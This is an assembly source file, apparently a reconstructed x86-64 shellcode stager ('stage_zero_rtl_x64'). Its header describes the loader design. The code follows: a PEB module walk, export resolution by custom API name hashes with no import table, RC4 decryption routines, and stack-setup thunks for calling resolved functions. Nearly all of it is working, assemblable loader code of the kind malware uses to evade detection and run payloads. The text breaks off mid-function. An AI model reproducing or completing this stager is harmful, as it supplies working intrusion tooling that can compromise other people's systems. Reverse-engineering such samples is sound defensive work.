/*
 * stage_zero_rtl_x64 - reconstructed position-independent x86-64 stage module
 * original record: 28_stage_zero_rtl_x64.bin (16064 bytes)
 *
 * Build: clang --target=x86_64-unknown-linux-gnu -c this.S -o obj; llvm-objcopy -O binary --only-section=.text obj out.bin
 * Layout: all code is position-independent and follows the original linear layout;
 *         the final 32 bytes are a constant tail table (all 0xff / 0x00) preserved as .byte.
 * Entry:  offset 0x0
 * API resolution: no IAT/imports.  A PEB module walk (module-name hash at 0x7d0)
 *         finds loaded DLLs; the export resolver at 0x610 resolves exports by the custom
 *         32-bit hash in the helper at 0x1250 (see inline API-hash comments).
 * Wait logic: RTL variant; no WaitForSingleObject call, returns to the caller after setup.
 * Encrypted data: none embedded as a ciphertext blob; string/fragment constants are built from
 *         immediates and annotated below.  Server-side RC4 wrapping is outside this module.
 */
.intel_syntax noprefix
.text
.globl _start

/* entry stub: stack alignment / argument shuffle, then jump to the module initializer */
.L0:
_start:
    sub rsp, 0x10   /* entry point (PIC) */
.L4:
    call .L2f80
.L9:
    jmp short .L2b
.Lb:
    jmp short .L15
.Ld:
    jmp short .L1f
.Lf:
    jmp short .L1f
.L11:
    jmp short .L2b
.L13:
    jmp short .L37
.L15:
    mov r10, rcx
.L18:
    mov rax, r9
.L1b:
    jmp qword ptr [rsp + 0x28]
.L1f:
    mov r10, rcx
.L22:
    mov rax, qword ptr [rsp + 0x30]
.L27:
    jmp qword ptr [rsp + 0x38]
.L2b:
    mov r10, rcx
.L2e:
    mov rax, qword ptr [rsp + 0x38]
.L33:
    jmp qword ptr [rsp + 0x40]
.L37:
    mov r10, rcx
.L3a:
    mov rax, qword ptr [rsp + 0x50]
.L3f:
    jmp qword ptr [rsp + 0x58]
.L43:
    .byte 0x66,0x2e,0x0f,0x1f,0x84,0x00,0x00,0x00,0x00,0x00   /* nop word ptr cs:[rax + rax] */
.L4d:
    .byte 0x0f,0x1f,0x00   /* nop dword ptr [rax] */
.L50:
    sub rsp, qword ptr [rdx + 0x20]
.L54:
    mov r8, rsp
.L57:
    mov r9, qword ptr [rdx + 0x18]
.L5b:
    mov r10, qword ptr [rdx + 0x20]
.L5f:
    xor r11, r11
.L62:
    jmp .L16e
.L67:
    mov r10, qword ptr [rcx]
.L6a:
    mov rax, qword ptr [rcx + 8]
.L6e:
    shl rax, 3
.L72:
    jmp .L184
.L77:
    mov rax, qword ptr [r13 + 0x10]
.L7b:
    test rax, rax
.L7e:
    je short .L98
.L80:
    cmp rax, 4
.L84:
    je short .Le0
.L86:
    cmp rax, 1
.L8a:
    je short .Laa
.L8c:
    cmp rax, 3
.L90:
    je short .Lce
.L92:
    cmp rax, 2
.L96:
    je short .Lbc
.L98:
    mov qword ptr [r13 + 0x10], rbx
.L9c:
    lea rbx, [rip]
.La3:
    sub rbx, -0x4f
.La7:
    jmp r10
.Laa:
    mov qword ptr [r13 + 0x10], rbp
.Lae:
    lea rbp, [rip]
.Lb5:
    sub rbp, -0x3d
.Lb9:
    jmp r10
.Lbc:
    mov qword ptr [r13 + 0x10], rdi
.Lc0:
    lea rdi, [rip]
.Lc7:
    sub rdi, -0x2b
.Lcb:
    jmp r10
.Lce:
    mov qword ptr [r13 + 0x10], rsi
.Ld2:
    lea rsi, [rip]
.Ld9:
    sub rsi, -0x19
.Ldd:
    jmp r10
.Le0:
    mov qword ptr [r13 + 0x10], r12
.Le4:
    lea r12, [rip]
.Leb:
    sub r12, -7
.Lef:
    jmp r10
.Lf2:
    mov rcx, qword ptr [r13 + 8]
.Lf6:
    test rcx, rcx
.Lf9:
    je short .L11a
.Lfb:
    cmp rcx, 2
.Lff:
    je short .L126
.L101:
    cmp rcx, 4
.L105:
    je short .L132
.L107:
    cmp rcx, 1
.L10b:
    je short .L120
.L10d:
    cmp rcx, 3
.L111:
    je short .L12c
.L113:
    mov rsp, qword ptr [r13]
.L117:
    pop r13
.L119:
    ret
.L11a:
    mov rbx, qword ptr [r13 + 0x10]
.L11e:
    jmp short .L113
.L120:
    mov rbp, qword ptr [r13 + 0x10]
.L124:
    jmp short .L113
.L126:
    mov rdi, qword ptr [r13 + 0x10]
.L12a:
    jmp short .L113
.L12c:
    mov rsi, qword ptr [r13 + 0x10]
.L130:
    jmp short .L113
.L132:
    mov r12, qword ptr [r13 + 0x10]
.L136:
    jmp short .L113
.L138:
    push r13
.L13a:
    mov r13, rdx
.L13d:
    mov qword ptr [rdx], rsp
.L140:
    sub rsp, 0x400
.L147:
    xor rax, rax
.L14a:
    push rax
.L14b:
    mov rax, qword ptr [rdx + 0x20]
.L14f:
    add rax, 0x10
.L153:
    and rax, 0xf
.L157:
    test rax, rax
.L15a:
    je .L50
.L160:
    and rsp, 0xfffffffffffffff0
.L164:
    pop rax
.L165:
    xor rax, rax
.L168:
    push rax
.L169:
    jmp .L50
.L16e:
    cmp r11, r10
.L171:
    jge .L67
.L177:
    mov al, byte ptr [r9 + r11]
.L17b:
    mov byte ptr [r8 + r11], al
.L17f:
    inc r11
.L182:
    jmp short .L16e
.L184:
    mov r8, qword ptr [rcx + rax + 8]
.L189:
    mov qword ptr [rsp + rax], r8
.L18d:
    sub rax, 8
.L191:
    jne short .L184
.L193:
    mov rdx, qword ptr [rcx + 0x18]
.L197:
    mov r8, qword ptr [rcx + 0x20]
.L19b:
    mov r9, qword ptr [rcx + 0x28]
.L19f:
    mov rcx, qword ptr [rcx + 0x10]
.L1a3:
    jmp .L77
.L1a8:
    .byte 0x0f,0x1f,0x84,0x00,0x00,0x00,0x00,0x00   /* nop dword ptr [rax + rax] */
.L1b0:
    push rbp
.L1b1:
    xor eax, eax
.L1b3:
    mov rbp, rsp
.L1b6:
    push r13
.L1b8:
    mov r13, rdx
.L1bb:
    push r12
.L1bd:
    push rdi
.L1be:
    mov rdi, r9
.L1c1:
    push rsi
.L1c2:
    mov esi, r8d
.L1c5:
    push rbx
.L1c6:
    mov rbx, rcx
.L1c9:
    and rsp, 0xfffffffffffffff0
.L1cd:
    sub rsp, 0x120
.L1d4:
    mov r9d, dword ptr [rbp + 0x30]
.L1d8:
    lea r12, [rsp + 0x20]
.L1dd:
    .byte 0x0f,0x1f,0x00   /* nop dword ptr [rax] */
.L1e0:
    mov byte ptr [r12 + rax], al
.L1e4:
    add rax, 1
.L1e8:
    cmp rax, 0x100
.L1ee:
    jne short .L1e0
.L1f0:
    mov r11, r12
.L1f3:
    xor r8d, r8d
.L1f6:
    xor r10d, r10d
.L1f9:
    .byte 0x0f,0x1f,0x80,0x00,0x00,0x00,0x00   /* nop dword ptr [rax] */
.L200:
    mov eax, r10d
.L203:
    movzx ecx, byte ptr [r11]
.L207:
    add r10d, 1
.L20b:
    add r11, 1
.L20f:
    cdq
.L210:
    idiv r9d
.L213:
    movsxd rdx, edx
.L216:
    movzx eax, byte ptr [rdi + rdx]
.L21a:
    add eax, ecx
.L21c:
    add eax, r8d
.L21f:
    movzx r8d, al
.L223:
    movzx eax, al
.L226:
    add rax, r12
.L229:
    movzx edx, byte ptr [rax]
.L22c:
    mov byte ptr [r11 - 1], dl
.L230:
    mov byte ptr [rax], cl
.L232:
    cmp r10d, 0x100
.L239:
    jne short .L200
.L23b:
    mov r9d, esi
.L23e:
    mov r8, rbx
.L241:
    mov rdx, r13
.L244:
    mov rcx, r12
.L247:
    call .L260
.L24c:
    lea rsp, [rbp - 0x28]
.L250:
    pop rbx
.L251:
    pop rsi
.L252:
    pop rdi
.L253:
    pop r12
.L255:
    pop r13
.L257:
    pop rbp
.L258:
    ret
.L259:
    nop
.L25a:
    nop
.L25b:
    nop
.L25c:
    nop
.L25d:
    nop
.L25e:
    nop
.L25f:
    nop
.L260:
    test r9d, r9d
.L263:
    je short .L2d0
.L265:
    push r14
.L267:
    xor r11d, r11d
.L26a:
    push rdi
.L26b:
    lea edi, [r9 - 1]
.L26f:
    push rsi
.L270:
    xor esi, esi
.L272:
    push rbx
.L273:
    xor ebx, ebx
.L275:
    .byte 0x0f,0x1f,0x00   /* nop dword ptr [rax] */
.L278:
    lea eax, [rsi + 1]
.L27b:
    movzx esi, al
.L27e:
    movzx eax, al
.L281:
    add rax, rcx
.L284:
    movzx r9d, byte ptr [rax]
.L288:
    lea r10d, [r9 + rbx]
.L28c:
    movzx ebx, r10b
.L290:
    movzx r10d, r10b
.L294:
    add r10, rcx
.L297:
    movzx r14d, byte ptr [r10]
.L29b:
    mov byte ptr [rax], r14b
.L29e:
    mov byte ptr [r10], r9b
.L2a1:
    add r9b, byte ptr [rax]
.L2a4:
    movzx r9d, r9b
.L2a8:
    movzx eax, byte ptr [rcx + r9]
.L2ad:
    xor al, byte ptr [r8 + r11]
.L2b1:
    mov byte ptr [rdx + r11], al
.L2b5:
    mov rax, r11
.L2b8:
    add r11, 1
.L2bc:
    cmp rax, rdi
.L2bf:
    jne short .L278
.L2c1:
    pop rbx
.L2c2:
    pop rsi
.L2c3:
    pop rdi
.L2c4:
    pop r14
.L2c6:
    ret
.L2c7:
    .byte 0x66,0x0f,0x1f,0x84,0x00,0x00,0x00,0x00,0x00   /* nop word ptr [rax + rax] */
.L2d0:
    ret
.L2d1:
    nop
.L2d2:
    nop
.L2d3:
    nop
.L2d4:
    nop
.L2d5:
    nop
.L2d6:
    nop
.L2d7:
    nop
.L2d8:
    nop
.L2d9:
    nop
.L2da:
    nop
.L2db:
    nop
.L2dc:
    nop
.L2dd:
    nop
.L2de:
    nop
.L2df:
    nop
.L2e0:
    push rbx
.L2e1:
    xor r9d, r9d
.L2e4:
    mov rbx, rdx
.L2e7:
    xor r11d, r11d
.L2ea:
    .byte 0x66,0x0f,0x1f,0x44,0x00,0x00   /* nop word ptr [rax + rax] */
.L2f0:
    mov eax, r9d
.L2f3:
    movzx r10d, byte ptr [rcx + r9]
.L2f8:
    cdq
.L2f9:
    idiv r8d
.L2fc:
    movsxd rdx, edx
.L2ff:
    movzx eax, byte ptr [rbx + rdx]
.L303:
    add eax, r10d
.L306:
    add eax, r11d
.L309:
    movzx r11d, al
.L30d:
    movzx eax, al
.L310:
    add rax, rcx
.L313:
    movzx edx, byte ptr [rax]
.L316:
    mov byte ptr [rcx + r9], dl
.L31a:
    add r9, 1
.L31e:
    mov byte ptr [rax], r10b
.L321:
    cmp r9, 0x100
.L328:
    jne short .L2f0
.L32a:
    pop rbx
.L32b:
    ret
.L32c:
    nop
.L32d:
    nop
.L32e:
    nop
.L32f:
    nop
.L330:
    movsxd rax, dword ptr [rdx + 0x3c]
.L334:
    mov r8d, ecx
.L337:
    add rdx, rax
.L33a:
    movzx eax, word ptr [rdx + 0x14]
.L33e:
    lea rax, [rdx + rax + 0x18]
.L343:
    cmp dword ptr [rax + 0x14], ecx
.L346:
    ja short .L37f
.L348:
    movzx edx, word ptr [rdx + 6]
.L34c:
    test dx, dx
.L34f:
    je short .L37c
.L351:
    sub edx, 1
.L354:
    movzx edx, dx
.L357:
    lea rdx, [rdx + rdx*4]
.L35b:
    lea r8, [rax + rdx*8 + 0x28]
.L360:
    mov edx, dword ptr [rax + 0xc]
.L363:
    cmp edx, ecx
.L365:
    ja short .L373
.L367:
    mov r9d, dword ptr [rax + 0x10]
.L36b:
    add r9d, edx
.L36e:
    cmp r9d, ecx
.L371:
    ja short .L388
.L373:
    add rax, 0x28
.L377:
    cmp r8, rax
.L37a:
    jne short .L360
.L37c:
    xor r8d, r8d
.L37f:
    mov eax, r8d
.L382:
    ret
.L383:
    .byte 0x0f,0x1f,0x44,0x00,0x00   /* nop dword ptr [rax + rax] */
.L388:
    mov r8d, dword ptr [rax + 0x14]
.L38c:
    sub r8d, edx
.L38f:
    add r8d, ecx
.L392:
    mov eax, r8d
.L395:
    ret
.L396:
    nop
.L397:
    nop
.L398:
    nop
.L399:
    nop
.L39a:
    nop
.L39b:
    nop
.L39c:
    nop
.L39d:
    nop
.L39e:
    nop
.L39f:
    nop
.L3a0:
    push r12
.L3a2:
    push rbp
.L3a3:
    push rdi
.L3a4:
    push rsi
.L3a5:
    push rbx
.L3a6:
    sub rsp, 0x20
.L3aa:
    movzx r12d, byte ptr [rsp + 0x70]
.L3b0:
    cmp dword ptr [rdx], r9d
.L3b3:
    ja .L470
.L3b9:
    mov rax, qword ptr gs:[0x30]
.L3c2:
    mov rax, qword ptr [rax + 0x60]
.L3c6:
    mov rdi, rcx
.L3c9:
    mov rbx, rdx
.L3cc:
    mov rbp, r8
.L3cf:
    mov esi, r9d
.L3d2:
    lea r8d, [r9 + 1]
.L3d6:
    mov edx, 8
.L3db:
    mov rcx, qword ptr [rax + 0x30]
.L3df:
    call qword ptr [rdi + 0x110]
.L3e5:
    mov r8, rax
.L3e8:
    mov eax, dword ptr [rbx]
.L3ea:
    cmp esi, eax
.L3ec:
    jbe short .L41a
.L3ee:
    mov rcx, r8
.L3f1:
    jmp short .L409
.L3f3:
    .byte 0x0f,0x1f,0x44,0x00,0x00   /* nop dword ptr [rax + rax] */
.L3f8:
    mov byte ptr [rcx], dl
.L3fa:
    mov eax, dword ptr [rbx]
.L3fc:
    add rcx, 1
.L400:
    add eax, 1
.L403:
    mov dword ptr [rbx], eax
.L405:
    cmp eax, esi
.L407:
    jae short .L41a
.L409:
    mov edx, eax
.L40b:
    movzx edx, byte ptr [rbp + rdx]
.L410:
    cmp dl, r12b
.L413:
    jne short .L3f8
.L415:
    add eax, 1
.L418:
    mov dword ptr [rbx], eax
.L41a:
    test r8, r8
.L41d:
    je short .L440
.L41f:
    mov rcx, r8
.L422:
    call .L36a0
.L427:
    test rax, rax
.L42a:
    je short .L440
.L42c:
    add rsp, 0x20
.L430:
    mov rax, r8
.L433:
    pop rbx
.L434:
    pop rsi
.L435:
    pop rdi
.L436:
    pop rbp
.L437:
    pop r12
.L439:
    ret
.L43a:
    .byte 0x66,0x0f,0x1f,0x44,0x00,0x00   /* nop word ptr [rax + rax] */
.L440:
    mov rax, qword ptr gs:[0x30]
.L449:
    mov rax, qword ptr [rax + 0x60]
.L44d:
    xor edx, edx
.L44f:
    mov rcx, qword ptr [rax + 0x30]
.L453:
    call qword ptr [rdi + 0x120]
.L459:
    add rsp, 0x20
.L45d:
    xor r8d, r8d
.L460:
    pop rbx
.L461:
    mov rax, r8
.L464:
    pop rsi
.L465:
    pop rdi
.L466:
    pop rbp
.L467:
    pop r12
.L469:
    ret
.L46a:
    .byte 0x66,0x0f,0x1f,0x44,0x00,0x00   /* nop word ptr [rax + rax] */
.L470:
    add rsp, 0x20
.L474:
    xor r8d, r8d
.L477:
    pop rbx
.L478:
    mov rax, r8
.L47b:
    pop rsi
.L47c:
    pop rdi
.L47d:
    pop rbp
.L47e:
    pop r12
.L480:
    ret
.L481:
    nop
.L482:
    nop
.L483:
    nop
.L484:
    nop
.L485:
    nop
.L486:
    nop
.L487:
    nop
.L488:
    nop
.L489:
    nop
.L48a:
    nop
.L48b:
    nop
.L48c:
    nop
.L48d:
    nop
.L48e:
    nop
.L48f:
    nop
.L490:
    lea eax, [rcx - 0x20]
.L493:
    cmp cl, 0x60
.L496:
    cmovbe eax, ecx
.L499:
    ret
.L49a:
    nop
.L49b:
    nop
.L49c:
    nop
.L49d:
    nop
.L49e:
    nop
.L49f:
    nop
.L4a0:
    push r13
.L4a2:
    mov r13, rdx
.L4a5:
    push r12
.L4a7:
    mov r12, rcx
.L4aa:
    mov rcx, r8
.L4ad:
    push rbp
.L4ae:
    push rdi
.L4af:
    xor edi, edi
.L4b1:
    push rsi
.L4b2:
    push rbx
.L4b3:
    mov rbx, r8
.L4b6:
    sub rsp, 0x28
.L4ba:
    call .L3680
.L4bf:
    mov rsi, rax
.L4c2:
    test r12, r12
.L4c5:
    je short .L4d1
.L4c7:
    mov rcx, r12
.L4ca:
    call .L3680
.L4cf:
    mov edi, eax
.L4d1:
    test r13, r13
.L4d4:
    je .L560
.L4da:
    mov rcx, r13
.L4dd:
    call .L3680
.L4e2:
    mov rbp, rax
.L4e5:
    lea eax, [rdi + rax]
.L4e8:
    cmp esi, eax
.L4ea:
    jl .L580
.L4f0:
    test edi, edi
.L4f2:
    setg dl
.L4f5:
    test ebp, ebp
.L4f7:
    setg al
.L4fa:
    test dl, dl
.L4fc:
    je .L5b0
.L502:
    test al, al
.L504:
    je .L5b0
.L50a:
    cmp edi, esi
.L50c:
    jg short .L580
.L50e:
    mov rdx, r12
.L511:
    mov rcx, rbx
.L514:
    call .L36d0
.L519:
    test rax, rax
.L51c:
    je short .L580
.L51e:
    mov rdx, r13
.L521:
    mov rcx, rbx
.L524:
    call .L36d0
.L529:
    test rax, rax
.L52c:
    je short .L580
.L52e:
    mov rcx, r12
.L531:
    call .L3680
.L536:
    add rbx, rax
.L539:
    mov r12, rbx
.L53c:
    je short .L580
.L53e:
    mov rcx, rbx
.L541:
    call .L3680
.L546:
    cmp ebp, eax
.L548:
    jg short .L580
.L54a:
    sub eax, ebp
.L54c:
    je short .L580
.L54e:
    cdqe
.L550:
    mov byte ptr [rbx + rax], 0
.L554:
    jmp short .L583
.L556:
    .byte 0x66,0x2e,0x0f,0x1f,0x84,0x00,0x00,0x00,0x00,0x00   /* nop word ptr cs:[rax + rax] */
.L560:
    cmp edi, esi
.L562:
    jg short .L580
.L564:
    test edi, edi
.L566:
    jle short .L580
.L568:
    mov rdx, r12
.L56b:
    mov rcx, rbx
.L56e:
    call .L36d0
.L573:
    test rax, rax
.L576:
    jne short .L598
.L578:
    .byte 0x0f,0x1f,0x84,0x00,0x00,0x00,0x00,0x00   /* nop dword ptr [rax + rax] */
.L580:
    xor r12d, r12d
.L583:
    add rsp, 0x28
.L587:
    mov rax, r12
.L58a:
    pop rbx
.L58b:
    pop rsi
.L58c:
    pop rdi
.L58d:
    pop rbp
.L58e:
    pop r12
.L590:
    pop r13
.L592:
    ret
.L593:
    .byte 0x0f,0x1f,0x44,0x00,0x00   /* nop dword ptr [rax + rax] */
.L598:
    mov rcx, r12
.L59b:
    call .L3680
.L5a0:
    lea r12, [rbx + rax]
.L5a4:
    jmp short .L583
.L5a6:
    .byte 0x66,0x2e,0x0f,0x1f,0x84,0x00,0x00,0x00,0x00,0x00   /* nop word ptr cs:[rax + rax] */
.L5b0:
    cmp edi, esi
.L5b2:
    jg short .L5b8
.L5b4:
    test dl, dl
.L5b6:
    jne short .L568
.L5b8:
    cmp esi, ebp
.L5ba:
    jl short .L580
.L5bc:
    test al, al
.L5be:
    je short .L580
.L5c0:
    mov rdx, r13
.L5c3:
    mov rcx, rbx
.L5c6:
    call .L36d0
.L5cb:
    test rax, rax
.L5ce:
    je short .L580
.L5d0:
    sub esi, ebp
.L5d2:
    je short .L580
.L5d4:
    movsxd rsi, esi
.L5d7:
    mov r12, rbx
.L5da:
    mov byte ptr [rbx + rsi], 0
.L5de:
    jmp short .L583
.L5e0:
    mov eax, ecx
.L5e2:
    xor eax, 9
.L5e5:
    lea edx, [rax + rcx]
.L5e8:
    mov eax, edx
.L5ea:
    shl eax, 0xd
.L5ed:
    xor eax, edx
.L5ef:
    mov edx, eax
.L5f1:
    shr edx, 0x13
.L5f4:
    add eax, edx
.L5f6:
    ret
.L5f7:
    nop
.L5f8:
    nop
.L5f9:
    nop
.L5fa:
    nop
.L5fb:
    nop
.L5fc:
    nop
.L5fd:
    nop
.L5fe:
    nop
.L5ff:
    nop
.L600:
    .byte 0xe9,0xdb,0xff,0xff,0xff   /* jmp 0x5e0 */
.L605:
    nop
.L606:
    nop
.L607:
    nop
.L608:
    nop
.L609:
    nop
.L60a:
    nop
.L60b:
    nop
.L60c:
    nop
.L60d:
    nop
.L60e:
    nop
.L60f:
    nop
/* API export resolver (PEB export directory walk, custom name hash) */
.L610:
    push rbp
.L611:
    mov rbp, rsp
.L614:
    push r15
.L616:
    push r14
.L618:
    push r13
.L61a:
    push r12
.L61c:
    mov r12, r8
.L61f:
    push rdi
.L620:
    push rsi
.L621:
    mov esi, edx
.L623:
    push rbx
.L624:
    and rsp, 0xfffffffffffffff0
.L628:
    sub rsp, 0x50
.L62c:
    movsxd r13, dword ptr [r8 + 0x3c]
.L630:
    mov qword ptr [rbp + 0x10], rcx
.L634:
    lea rax, [r13 + r8]
.L639:
    xor r13d, r13d
.L63c:
    mov ebx, dword ptr [rax + 0x88]
.L642:
    mov qword ptr [rsp + 0x20], rax
.L647:
    add rbx, r8
.L64a:
    mov eax, dword ptr [rbx + 0x24]
.L64d:
    mov edi, dword ptr [rbx + 0x20]
.L650:
    mov dword ptr [rsp + 0x2c], eax
.L654:
    mov eax, dword ptr [rbx + 0x1c]
.L657:
    add rdi, r8
.L65a:
    mov dword ptr [rsp + 0x28], eax
.L65e:
    mov eax, dword ptr [rbx + 0x18]
.L661:
    test eax, eax
.L663:
    jne short .L67a
.L665:
    jmp short .L6d0
.L667:
    .byte 0x66,0x0f,0x1f,0x84,0x00,0x00,0x00,0x00,0x00   /* nop word ptr [rax + rax] */
.L670:
    add r13d, 1
.L674:
    cmp dword ptr [rbx + 0x18], r13d
.L678:
    jbe short .L6d0
.L67a:
    mov r15d, r13d
.L67d:
    mov ecx, dword ptr [rdi + r15*4]
.L681:
    lea r14, [rcx + r12]
.L685:
    mov rcx, r14
.L688:
    call .L1250
.L68d:
    cmp eax, esi
.L68f:
    jne short .L670
.L691:
    mov ecx, dword ptr [rsp + 0x2c]
.L695:
    lea rax, [r12 + r15*2]
.L699:
    mov edx, dword ptr [rsp + 0x28]
.L69d:
    mov rsi, qword ptr [rsp + 0x20]
.L6a2:
    movzx eax, word ptr [rax + rcx]
.L6a6:
    lea rax, [r12 + rax*4]
.L6aa:
    mov eax, dword ptr [rax + rdx]
.L6ad:
    mov edx, dword ptr [rsi + 0x88]
.L6b3:
    cmp eax, edx
.L6b5:
    jbe short .L6c1
.L6b7:
    add edx, dword ptr [rsi + 0x8c]
.L6bd:
    cmp eax, edx
.L6bf:
    jb short .L6e8
.L6c1:
    add rax, r12
.L6c4:
    jmp short .L6d2
.L6c6:
    .byte 0x66,0x2e,0x0f,0x1f,0x84,0x00,0x00,0x00,0x00,0x00   /* nop word ptr cs:[rax + rax] */
.L6d0:
    xor eax, eax
.L6d2:
    lea rsp, [rbp - 0x38]
.L6d6:
    pop rbx
.L6d7:
    pop rsi
.L6d8:
    pop rdi
.L6d9:
    pop r12
.L6db:
    pop r13
.L6dd:
    pop r14
.L6df:
    pop r15
.L6e1:
    pop rbp
.L6e2:
    ret
.L6e3:
    .byte 0x0f,0x1f,0x44,0x00,0x00   /* nop dword ptr [rax + rax] */
.L6e8:
    mov rcx, r14
.L6eb:
    mov qword ptr [rsp + 0x48], r14
.L6f0:
    mov qword ptr [rsp + 0x38], 0
.L6f9:
    mov qword ptr [rsp + 0x40], 0
.L702:
    call .L3680
.L707:
    mov rcx, r14
.L70a:
    mov word ptr [rsp + 0x40], ax
.L70f:
    call .L3680
.L714:
    lea rdx, [rsp + 0x40]
.L719:
    xor r8d, r8d
.L71c:
    mov rcx, r12
.L71f:
    add eax, 1
.L722:
    lea r9, [rsp + 0x38]
.L727:
    mov word ptr [rsp + 0x42], ax
.L72c:
    mov rax, qword ptr [rbp + 0x10]
.L730:
    call qword ptr [rax + 0x138]
.L736:
    mov rax, qword ptr [rsp + 0x38]
.L73b:
    jmp short .L6d2
.L73d:
    nop
.L73e:
    nop
.L73f:
    nop
.L740:
    test rcx, rcx
.L743:
    je short .L7c2
.L745:
    push rsi
.L746:
    mov rsi, rdx
.L749:
    lea rax, [rcx + 0x1000]
.L750:
    push rbx
.L751:
    movsxd rdx, dword ptr [rcx + 0x3c]
.L755:
    mov r11d, dword ptr [rdx + rcx + 0x1c]
.L75a:
    add r11, rax
.L75d:
    cmp rax, r11
.L760:
    jae short .L7bd
.L762:
    movzx ecx, byte ptr [rcx + 0x1000]
.L769:
    movzx edx, byte ptr [rsi]
.L76c:
    jmp short .L77a
.L76e:
    .byte 0x66,0x90   /* nop */
.L770:
    cmp r10b, dl
.L773:
    je short .L7a8
.L775:
    cmp rax, r11
.L778:
    jae short .L7bd
.L77a:
    mov rbx, rax
.L77d:
    add rax, 1
.L781:
    mov r10d, ecx
.L784:
    movzx ecx, byte ptr [rax]
.L787:
    cmp r8d, 2
.L78b:
    jne short .L770
.L78d:
    cmp r10b, dl
.L790:
    jne short .L775
.L792:
    cmp cl, byte ptr [rsi + 1]
.L795:
    jne short .L775
.L797:
    mov qword ptr [r9], rbx
.L79a:
    mov eax, 1
.L79f:
    pop rbx
.L7a0:
    pop rsi
.L7a1:
    ret
.L7a2:
    .byte 0x66,0x0f,0x1f,0x44,0x00,0x00   /* nop word ptr [rax + rax] */
.L7a8:
    cmp cl, byte ptr [rsi + 1]
.L7ab:
    jne short .L775
.L7ad:
    movzx r10d, byte ptr [rsi + 2]
.L7b2:
    cmp byte ptr [rax + 1], r10b
.L7b6:
    je short .L797
.L7b8:
    cmp rax, r11
.L7bb:
    jb short .L77a
.L7bd:
    xor eax, eax
.L7bf:
    pop rbx
.L7c0:
    pop rsi
.L7c1:
    ret
.L7c2:
    xor eax, eax
.L7c4:
    ret
.L7c5:
    nop
.L7c6:
    nop
.L7c7:
    nop
.L7c8:
    nop
.L7c9:
    nop
.L7ca:
    nop
.L7cb:
    nop
.L7cc:
    nop
.L7cd:
    nop
.L7ce:
    nop
.L7cf:
    nop
/* PEB module lookup by uppercase UTF-16LE module-name hash */
.L7d0:
    push rbp
.L7d1:
    mov rbp, rsp
.L7d4:
    push r13
.L7d6:
    push r12
.L7d8:
    push rdi
.L7d9:
    push rsi
.L7da:
    push rbx
.L7db:
    and rsp, 0xfffffffffffffff0
.L7df:
    sub rsp, 0x90
.L7e6:
    mov rax, qword ptr gs:[0x60]
.L7ef:
    mov rax, qword ptr [rax + 0x18]
.L7f3:
    mov r13, qword ptr [rax + 0x10]
.L7f7:
    test r13, r13
.L7fa:
    je .L910
.L800:
    mov rsi, rcx
.L803:
    mov ebx, edx
.L805:
    lea rdi, [rsp + 0x20]
.L80a:
    mov r12d, r8d
.L80d:
    jmp short .L82d
.L80f:
    nop
.L810:
    mov rcx, r8
.L813:
    call .L1320
.L818:
    cmp eax, ebx
.L81a:
    je .L91f
.L820:
    mov r13, qword ptr [r13]
.L824:
    test r13, r13
.L827:
    je .L910
.L82d:
    cmp qword ptr [r13 + 0x30], 0
.L832:
    je .L910
.L838:
    mov r8, qword ptr [r13 + 0x60]
.L83c:
    test r8, r8
.L83f:
    je .L910
.L845:
    test ebx, ebx
.L847:
    jne short .L810
.L849:
    movzx r9d, word ptr [r13 + 0x58]
.L84e:
    mov qword ptr [rsp + 0x20], 0
.L857:
    mov qword ptr [rsp + 0x28], 0
.L860:
    mov qword ptr [rsp + 0x30], 0
.L869:
    mov qword ptr [rsp + 0x38], 0
.L872:
    mov qword ptr [rsp + 0x40], 0
.L87b:
    mov qword ptr [rsp + 0x48], 0
.L884:
    mov qword ptr [rsp + 0x50], 0
.L88d:
    mov qword ptr [rsp + 0x58], 0
.L896:
    mov qword ptr [rsp + 0x60], 0
.L89f:
    mov qword ptr [rsp + 0x68], 0
.L8a8:
    mov qword ptr [rsp + 0x70], 0
.L8b1:
    mov qword ptr [rsp + 0x78], 0
.L8ba:
    mov dword ptr [rsp + 0x80], 0
.L8c5:
    test r9d, r9d
.L8c8:
    je short .L8ea
.L8ca:
    xor ecx, ecx
.L8cc:
    xor edx, edx
.L8ce:
    xor eax, eax
.L8d0:
    movsxd rdx, edx
.L8d3:
    add ecx, 1
.L8d6:
    movzx edx, byte ptr [r8 + rdx]
.L8db:
    mov byte ptr [rsp + rax + 0x20], dl
.L8df:
    movzx eax, cx
.L8e2:
    lea edx, [rax + rax]
.L8e5:
    cmp edx, r9d
.L8e8:
    jl short .L8d0
.L8ea:
    mov rdx, rdi
.L8ed:
    mov rcx, rsi
.L8f0:
    call .Lbe0
.L8f5:
    test eax, eax
.L8f7:
    je .L820
.L8fd:
    mov rax, qword ptr [r13 + 0x30]
.L901:
    lea rsp, [rbp - 0x28]
.L905:
    pop rbx
.L906:
    pop rsi
.L907:
    pop rdi
.L908:
    pop r12
.L90a:
    pop r13
.L90c:
    pop rbp
.L90d:
    ret
.L90e:
    .byte 0x66,0x90   /* nop */
.L910:
    xor eax, eax
.L912:
    lea rsp, [rbp - 0x28]
.L916:
    pop rbx
.L917:
    pop rsi
.L918:
    pop rdi
.L919:
    pop r12
.L91b:
    pop r13
.L91d:
    pop rbp
.L91e:
    ret
.L91f:
    test r12d, r12d
.L922:
    je short .L8fd
.L924:
    mov rax, qword ptr [r13 + 0x50]
.L928:
    jmp short .L912
.L92a:
    nop
.L92b:
    nop
.L92c:
    nop
.L92d:
    nop
.L92e:
    nop
.L92f:
    nop
.L930:
    mov rax, qword ptr gs:[0x60]
.L939:
    mov rax, qword ptr [rax + 0x18]
.L93d:
    jmp short .L944
.L93f:
    nop
.L940:
    sub rax, 1
.L944:
    cmp word ptr [rax], 0x5a4d   /* literal "MZ" */
.L949:
    jne short .L940
.L94b:
    movsxd rdx, dword ptr [rax + 0x3c]
.L94f:
    lea rcx, [rdx - 0x40]
.L953:
    cmp rcx, 0x3bf
.L95a:
    ja short .L940
.L95c:
    cmp dword ptr [rax + rdx], 0x4550
.L963:
    jne short .L940
.L965:
    ret
.L966:
    nop
.L967:
    nop
.L968:
    nop
.L969:
    nop
.L96a:
    nop
.L96b:
    nop
.L96c:
    nop
.L96d:
    nop
.L96e:
    nop
.L96f:
    nop
.L970:
    push rbp
.L971:
    mov r10, rcx
.L974:
    push rdi
.L975:
    push rsi
.L976:
    push rbx
.L977:
    mov rbx, rdx
.L97a:
    .byte 0x66,0x0f,0x1f,0x44,0x00,0x00   /* nop word ptr [rax + rax] */
.L980:
    mov r10d, dword ptr [r10 + 8]
.L984:
    add r10, rbx
.L987:
    movzx edi, byte ptr [r10]
.L98b:
